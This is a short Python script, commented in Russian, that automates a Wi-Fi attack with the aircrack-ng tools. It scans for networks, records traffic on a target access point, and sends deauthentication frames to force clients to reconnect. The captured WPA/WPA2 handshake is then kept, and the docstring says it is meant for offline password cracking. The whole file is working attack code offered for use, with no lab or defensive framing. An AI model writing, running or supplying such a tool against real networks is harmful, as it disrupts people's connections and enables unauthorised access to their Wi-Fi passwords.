#!/usr/bin/env python3
"""
Wi-Fi Handshake Capture — захват WPA/WPA2 handshake для последующего перебора на ПК
"""
import subprocess
import time
import os
import signal

class HandshakeCapture:
    def __init__(self):
        self.airodump_proc = None
        self.aireplay_proc = None
        self.running = False
        self.output_dir = "/tmp/handshake_capture"

    def scan(self):
        """Сканирование Wi-Fi сетей через airodump"""
        try:
            result = subprocess.run(
                ["sudo", "airodump-ng", "wlan0mon"],
                capture_output=True, text=True, timeout=10
            )
            return result.stdout
        except:
            return "Сканирование не удалось. Включи monitor mode: airmon-ng start wlan0"

    def start_capture(self, bssid, channel, iface="wlan0mon"):
        """Захват handshake на целевой сети"""
        os.makedirs(self.output_dir, exist_ok=True)
        self.running = True

        # Запускаем airodump-ng на нужном канале
        cmd = [
            "sudo", "airodump-ng", "-c", str(channel),
            "--bssid", bssid, "-w", f"{self.output_dir}/capture",
            iface
        ]
        self.airodump_proc = subprocess.Popen(
            cmd, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL
        )

        # Отправляем deauth для принудительного переподключения
        time.sleep(2)
        cmd_deauth = [
            "sudo", "aireplay-ng", "-0", "5", "-a", bssid, iface
        ]
        self.aireplay_proc = subprocess.Popen(
            cmd_deauth, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL
        )

        return True

    def stop_capture(self):
        """Остановка захвата"""
        self.running = False
        for proc in [self.aireplay_proc, self.airodump_proc]:
            if proc:
                try:
                    proc.send_signal(signal.SIGTERM)
                    proc.wait(timeout=3)
                except:
                    proc.kill()
        self.airodump_proc = None
        self.aireplay_proc = None

    def get_captures(self):
        """Список захваченных файлов"""
        files = []
        for f in os.listdir(self.output_dir):
            if f.endswith(".cap") or f.endswith(".hc22000"):
                files.append(f)
        return files

    def get_latest_cap(self):
        """Путь к последнему .cap файлу"""
        files = [f for f in os.listdir(self.output_dir) if f.endswith(".cap")]
        if not files:
            return None
        full_paths = [os.path.join(self.output_dir, f) for f in files]
        return max(full_paths, key=os.path.getmtime)
